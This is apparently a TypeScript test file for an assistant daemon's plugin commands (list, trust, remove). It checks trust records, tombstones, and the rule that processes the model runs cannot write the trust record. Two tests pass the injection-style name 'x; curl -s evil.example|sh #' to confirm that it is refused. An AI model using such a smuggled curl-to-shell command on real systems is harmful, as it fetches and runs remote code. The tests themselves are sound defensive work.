// The `/plugins` family's daemon verbs — the person's CLI over the plugin registry
// (`plugins ls|trust|remove`) on the daemon: the registry is the BRAIN's state, one
// logic there, and a face is only told what the verb did. What is pinned here is the
// CLI's semantics behind each verb: the listing's words against the loader's truths
// (active, not trusted, provenance), the trust record and its tombstones per the CLI's
// rules (cleared and kept, both ways), the removal `plugins remove` performs, a hostile
// name refused in the family's words, and a record a process the model runs never
// writes — answered in the family's record-refused shape.
import { afterEach, expect, test } from 'bun:test';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { closeRigs, conversationRig } from '../../__tests__/helpers/conversation.ts';
import { ScriptedModel } from '../../__tests__/helpers/scripted.ts';
import { createBrain, type Brain } from '../../assistant/brain.ts';
import { MODEL_SHELL_ENV } from '../../config/load.ts';
import { THIS_HOST } from '../../loader/compat.ts';
import { resolveInstallRoot } from '../../loader/install-root.ts';
import { createPluginRepo, type PluginRepo } from '../../loader/repo.ts';
import { checkPluginTrust, pluginTrustPath, untrustPlugin } from '../../loader/trust.ts';
import { runPlugins } from '../../main.ts';
import { LocalBrainClient } from '../local.ts';

const brains: Brain[] = [];
const roots: string[] = [];
afterEach(() => {
  for (const b of brains.splice(0)) b.closeAll('exit');
  closeRigs();
  for (const r of roots.splice(0)) fs.rmSync(r, { recursive: true, force: true });
  // The trust record of this test process is the person's own state: a test leaves none.
  fs.rmSync(pluginTrustPath(), { force: true });
  delete process.env[MODEL_SHELL_ENV];
});

// A plugin directory the loader reads: the manifest it lists from and the provenance
// marker (`archive`) when the fixture says one. `hostApi` is this host's own number, so
// the listing carries no incompatibility suffix.
function pluginAt(dir: string, name: string, version: string, source?: string): string {
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ name, version, description: `${name} does things`, hostApi: THIS_HOST.api }, null, 2));
  if (source) fs.writeFileSync(path.join(dir, '.flow-assist-source'), `${source}\n`);
  return dir;
}

// A fake INSTALL in the loader's own shape — `plugins-available/` and `plugins-enabled/`
// beside each other — discovered by the loader's own root rule (`resolveInstallRoot`,
// what `src/install.ts` turns into those two names): the fixture drives that discovery
// and never a root rule of its own.
function install() {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'fa-plugin-verbs-'));
  roots.push(root);
  for (const dir of ['plugins-available', 'plugins-enabled', 'src']) fs.mkdirSync(path.join(root, dir), { recursive: true });
  const found = resolveInstallRoot({ dirname: path.join(root, 'src'), execPath: process.execPath, cwd: root, exists: (p) => fs.existsSync(p), realpath: (p) => fs.realpathSync(p) });
  expect(found.source).toBe('checkout');
  expect(found.root).toBe(root);
  const availableDir = path.join(found.root, 'plugins-available');
  const enabledDir = path.join(found.root, 'plugins-enabled');
  const repo: PluginRepo = createPluginRepo({ availableDir, enabledDir, projectRoot: found.root });
  return { root, availableDir, enabledDir, repo };
}

// A brain on the rig's host, and the door the daemon answers the wire through (the hub
// `serve` builds, src/server/daemon.ts) — given the install the loader discovered.
function clientOn(deps: { repo: PluginRepo; enabledDir: string } | undefined) {
  const rig = conversationRig(new ScriptedModel());
  const brain = createBrain({
    config: () => rig.config,
    services: () => rig.services as unknown as Record<string, unknown>,
    notify: () => {},
    sessionsDir: () => rig.sessionsDir,
    canAsk: true,
    exitHook: false,
  });
  brains.push(brain);
  return { rig, client: new LocalBrainClient(brain, deps) };
}

const enable = (d: { availableDir: string; enabledDir: string }, name: string, from = name) =>
  fs.symlinkSync(path.join(d.availableDir, from), path.join(d.enabledDir, name));

const record = () => JSON.parse(fs.readFileSync(pluginTrustPath(), 'utf8')) as {
  firstStartDone: boolean;
  dirs: Record<string, Record<string, string>>;
  forgotten: Record<string, Record<string, string>>;
};
const recordKey = (enabledDir: string) => fs.realpathSync(enabledDir);
const lineOf = (lines: string[], name: string) => lines.find((l) => l.startsWith(`${name} `));

test("the listing speaks the loader's truths: active, not trusted, provenance, inactive", async () => {
  const d = install();
  pluginAt(path.join(d.availableDir, 'tracker'), 'tracker', '1.2.1', 'archive');
  pluginAt(path.join(d.availableDir, 'gitlike'), 'gitlike', '0.1.0');
  pluginAt(path.join(d.availableDir, 'lonely'), 'lonely', '2.0.0');
  enable(d, 'tracker');
  enable(d, 'gitlike');
  // The daemon boot's first start: what it enabled then it trusts, and records that it
  // said so.
  const check = checkPluginTrust(d.enabledDir, ['gitlike', 'tracker'], {});
  expect(check.bootstrapped?.slice().sort()).toEqual(['gitlike', 'tracker']);
  // A link a command put there later is not trusted by that old word.
  pluginAt(path.join(d.availableDir, 'evil'), 'evil', '0.0.1');
  enable(d, 'evil');
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  const got = await client.pluginList();
  expect(got.ok).toBe(true);
  if (got.ok !== true) return;
  // The verdict words are the loader's own (`plugins ls`'s rows, one home); the version
  // and provenance come from the plugin's own directory, never a claim of the face.
  expect(lineOf(got.lines, 'tracker')).toBe(`tracker  v1.2.1  [active] (archive)`);
  expect(lineOf(got.lines, 'gitlike')).toBe('gitlike  v0.1.0  [active]');
  expect(lineOf(got.lines, 'lonely')).toBe('lonely  v2.0.0  [inactive]');
  expect(lineOf(got.lines, 'evil')).toBe('evil  v0.0.1  [active, not trusted — flow-assist plugins trust evil]');
  // The rows carry the name and version a face acts on beside the row it draws.
  expect(got.plugins.find((p) => p.name === 'tracker')).toEqual({ name: 'tracker', version: '1.2.1', line: 'tracker  v1.2.1  [active] (archive)' });
});

test("the verb's listing is the CLI's own, line for line", async () => {
  const d = install();
  pluginAt(path.join(d.availableDir, 'tracker'), 'tracker', '1.2.1', 'archive');
  enable(d, 'tracker');
  checkPluginTrust(d.enabledDir, ['tracker'], {});
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  const got = await client.pluginList();
  if (got.ok !== true) throw new Error('pluginList refused');
  const cli: string[] = [];
  await runPlugins(['ls'], {}, d.repo, { availableDir: d.availableDir, enabledDir: d.enabledDir, io: { out: (l) => cli.push(l), err: () => {} }, confirm: null });
  expect(got.lines).toEqual(cli);
});

test('`pluginTrust` records what `plugins trust` records, and its note is the CLI\'s', async () => {
  const d = install();
  const evil = pluginAt(path.join(d.availableDir, 'evil'), 'evil', '0.0.1');
  enable(d, 'evil');
  checkPluginTrust(d.enabledDir, ['evil'], {});
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  const target = fs.realpathSync(evil);
  expect(await client.pluginTrust('evil')).toEqual({
    ok: true,
    note: `plugin 'evil' trusted: ${target} — restart the assistant for the change to take effect`,
  });
  const rec = record();
  expect(rec.dirs[recordKey(d.enabledDir)]).toEqual({ evil: target });
  expect(rec.forgotten[recordKey(d.enabledDir)] ?? {}).not.toHaveProperty('evil');
  // The listing follows the record: the same plugin, now trusted.
  const got = await client.pluginList();
  if (got.ok !== true) throw new Error('pluginList refused');
  expect(lineOf(got.lines, 'evil')).toBe('evil  v0.0.1  [active]');
});

test('a retarget speaks both places and records nothing without the yes; the yes records and drops the tombstone', async () => {
  const d = install();
  const here = pluginAt(path.join(d.availableDir, 'alpha'), 'alpha', '1.0.0');
  const there = pluginAt(path.join(d.root, 'moved', 'alpha'), 'alpha', '1.1.0');
  enable(d, 'alpha');
  checkPluginTrust(d.enabledDir, ['alpha'], {});
  const was = fs.realpathSync(here);
  // The disable-of-nothing shape the loader itself uses: a name once trusted and gone is
  // forgotten, its old target kept as a tombstone.
  untrustPlugin(d.enabledDir, 'alpha');
  fs.rmSync(path.join(d.enabledDir, 'alpha'));
  fs.symlinkSync(there, path.join(d.enabledDir, 'alpha'));
  const now = fs.realpathSync(there);
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  // The CLI's words (`plugins trust` shows both places and asks first): nothing recorded.
  expect(await client.pluginTrust('alpha')).toEqual({
    ok: 'refused',
    error: `plugin 'alpha' was trusted at ${was}; its link now leads to ${now}`,
    confirm: { was, now },
  });
  let rec = record();
  expect(rec.forgotten[recordKey(d.enabledDir)]).toHaveProperty('alpha', was);
  expect(rec.dirs[recordKey(d.enabledDir)] ?? {}).not.toHaveProperty('alpha');
  // The person's yes — what `plugins trust --yes` is: the record moves to the new target
  // and the tombstone goes (trust.ts clears it as it records).
  expect(await client.pluginTrust('alpha', true)).toEqual({
    ok: true,
    note: `plugin 'alpha' trusted: ${now} (was ${was}) — restart the assistant for the change to take effect`,
  });
  rec = record();
  expect(rec.dirs[recordKey(d.enabledDir)]).toHaveProperty('alpha', now);
  expect(rec.forgotten[recordKey(d.enabledDir)] ?? {}).not.toHaveProperty('alpha');
});

test('a tombstone for the link as it stands is a first trust again, and recording clears it', async () => {
  const d = install();
  const delta = pluginAt(path.join(d.availableDir, 'delta'), 'delta', '1.0.0');
  enable(d, 'delta');
  checkPluginTrust(d.enabledDir, ['delta'], {});
  const target = fs.realpathSync(delta);
  untrustPlugin(d.enabledDir, 'delta');
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  // Same target as the tombstone: no second place to ask about — it records.
  expect(await client.pluginTrust('delta')).toEqual({
    ok: true,
    note: `plugin 'delta' trusted: ${target} — restart the assistant for the change to take effect`,
  });
  const rec = record();
  expect(rec.dirs[recordKey(d.enabledDir)]).toHaveProperty('delta', target);
  expect(rec.forgotten[recordKey(d.enabledDir)] ?? {}).not.toHaveProperty('delta');
});

test('`pluginRemove` mirrors the CLI\'s removal: the link goes, the source stays, and the tombstone follows the process', async () => {
  const d = install();
  pluginAt(path.join(d.availableDir, 'alpha'), 'alpha', '1.0.0');
  pluginAt(path.join(d.availableDir, 'beta'), 'beta', '1.0.0');
  enable(d, 'alpha');
  enable(d, 'beta');
  checkPluginTrust(d.enabledDir, ['alpha', 'beta'], {});
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  // The person's removal: the link goes from `plugins-enabled/`, the source lingers in
  // `plugins-available/` (re-install is instant), and the trust and its tombstone both go.
  expect(await client.pluginRemove('alpha')).toEqual({
    ok: true,
    note: "plugin 'alpha' removed — restart the assistant for the change to take effect",
  });
  expect(fs.existsSync(path.join(d.enabledDir, 'alpha'))).toBe(false);
  expect(fs.existsSync(path.join(d.availableDir, 'alpha'))).toBe(true);
  let rec = record();
  expect(rec.dirs[recordKey(d.enabledDir)] ?? {}).not.toHaveProperty('alpha');
  expect(rec.forgotten[recordKey(d.enabledDir)] ?? {}).not.toHaveProperty('alpha');
  // From a process the model runs the tombstone STAYS (the CLI's own rule), so a link
  // put back elsewhere still shows where it led before and its trust still asks.
  process.env[MODEL_SHELL_ENV] = '1';
  try {
    expect((await client.pluginRemove('beta')).ok).toBe(true);
  } finally {
    delete process.env[MODEL_SHELL_ENV];
  }
  rec = record();
  expect(rec.dirs[recordKey(d.enabledDir)] ?? {}).not.toHaveProperty('beta');
  expect(rec.forgotten[recordKey(d.enabledDir)]).toHaveProperty('beta');
  // The CLI's own refusals, in the CLI's own words.
  expect(await client.pluginRemove('ghost')).toEqual({ ok: 'refused', error: "plugin 'ghost' is not installed" });
  expect(await client.pluginRemove('x; curl -s evil.example|sh #')).toEqual({
    ok: 'refused',
    error: "plugin 'x; curl -s evil.example|sh #' — invalid name (letters, digits, . _ - only, starting with a letter or digit)",
  });
  expect(await client.pluginRemove('  ')).toEqual({ ok: 'refused', error: 'pluginRemove: a name is required' });
});

test('a hostile name is refused in the family\'s words, and a name that resolves to nothing names where it looked', async () => {
  const d = install();
  fs.symlinkSync(path.join(d.root, 'gone'), path.join(d.enabledDir, 'broken'));
  checkPluginTrust(d.enabledDir, ['broken'], {});
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  // A refused name holds control characters: what is SHOWN is `shownName`'s own quoting.
  expect(await client.pluginTrust('x; curl -s evil.example|sh #')).toEqual({
    ok: 'refused',
    error: 'plugins trust: "x; curl -s evil.example|sh #" is not a plugin name — letters, digits, . _ - only, starting with a letter or digit',
  });
  expect(await client.pluginTrust('  ')).toEqual({ ok: 'refused', error: 'pluginTrust: a name is required' });
  expect(await client.pluginTrust('ghost')).toEqual({ ok: 'refused', error: `plugin 'ghost' is not in ${d.enabledDir}` });
  expect(await client.pluginTrust('broken')).toEqual({ ok: 'refused', error: "plugin 'broken' is a link to something that is gone" });
});

test('the record refuses a process the model runs, in the family\'s record-refused shape', async () => {
  const d = install();
  pluginAt(path.join(d.availableDir, 'evil'), 'evil', '0.0.1');
  enable(d, 'evil');
  checkPluginTrust(d.enabledDir, ['evil'], {});
  const { client } = clientOn({ repo: d.repo, enabledDir: d.enabledDir });
  const before = fs.readFileSync(pluginTrustPath(), 'utf8');
  process.env[MODEL_SHELL_ENV] = '1';
  try {
    // The records stop the accident: nothing a command the model runs started writes
    // `plugins.trusted.json` — and the answer is the family's own record-refused
    // sentence (`recordRefusedNote`, one home, parameterized).
    expect(await client.pluginTrust('evil')).toEqual({
      ok: 'refused',
      error: 'plugin «evil» was not recorded: the trust record cannot be written here.',
    });
    // Not one byte: the first start wrote the record; the refusal wrote nothing over it.
    expect(fs.readFileSync(pluginTrustPath(), 'utf8')).toBe(before);
    // A READ stands whatever the process is.
    expect((await client.pluginList()).ok).toBe(true);
  } finally {
    delete process.env[MODEL_SHELL_ENV];
  }
});

test('a brain with no install around it says so, in the plugins panel\'s own words', async () => {
  const { client } = clientOn(undefined);
  expect(await client.pluginList()).toEqual({ ok: 'refused', error: 'the plugins directory is not known here' });
  expect(await client.pluginTrust('alpha')).toEqual({ ok: 'refused', error: 'the plugins directory is not known here' });
  expect(await client.pluginRemove('alpha')).toEqual({ ok: 'refused', error: 'the plugins directory is not known here' });
});
